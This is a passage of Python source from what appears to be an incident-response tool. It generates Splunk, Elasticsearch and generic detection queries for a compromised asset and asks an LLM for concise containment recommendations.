            return template.replace("{asset}", asset)
        return f'index=security host="{asset}" | search {step["detection"]} | stats count by src_ip, action'

    def _elastic_query(self, step: Dict[str, Any], asset: str) -> str:
        """Generate Elasticsearch/Kibana query with technique-specific templates."""
        mitre = step.get("mitre", "")
        template = self._ELASTIC_TEMPLATES.get(mitre)
        if template:
            raw = json.dumps(template)
            return raw.replace("{asset}", asset)
        return json.dumps({
            "query": {
                "bool": {
                    "must": [
                        {"match": {"host.name": asset}},
                        {"match": {"event.category": "process"}},
                    ]
                }
            }
        })

    def _generic_query(self, step: Dict[str, Any], asset: str) -> str:
        """Generate generic detection query."""
        return f"host={asset} AND ({step['detection']})"

    async def _enhance_with_llm(
        self,
        response: IncidentResponse,
        details: Dict[str, Any],
        infra: Dict[str, Any],
    ) -> IncidentResponse:
        """Use LLM to enhance response with context-specific recommendations."""
        if self._llm is None:
            logger.debug("IncidentResponse: no LLM provider configured — skipping enhancement")
            return response

        try:
            import asyncio as _asyncio

            prompt = (
                f"Incident type: {response.incident_type}\n"
                f"Compromised asset: {response.compromised_asset}\n"
                f"Severity: {response.severity}\n"
                f"Known details: {json.dumps(details, indent=2)}\n"
                f"Infrastructure: {json.dumps(infra, indent=2)}\n\n"
                f"The predicted attacker actions are already generated. "
                f"Provide 3 additional context-specific recommendations that "
                f"account for the specific infrastructure details. Be concise."
            )

            result = await _asyncio.wait_for(
                self._llm.acomplete(
                    system_prompt=(
                        "You are an incident response expert. Given an active security incident, "
                        "provide specific, actionable recommendations. Be extremely concise — "
                        "security teams are under time pressure."
                    ),
                    prompt=prompt,
                    temperature=0.1,
                    max_tokens=500,
                ),
                timeout=30.0,
            )

            # Add LLM recommendations to containment plan
            if result:
                for line in result.strip().split("\n"):
                    line = line.strip().lstrip("0123456789.-) ")
                    if line and len(line) > 10:
                        response.containment.short_term_actions.append(f"[AI] {line}")

        except _asyncio.TimeoutError:
            logger.warning("IncidentResponse: LLM enhancement timed out after 30s")
        except Exception as exc:
            logger.warning("IncidentResponse: LLM enhancement failed: %s", exc)

        return response
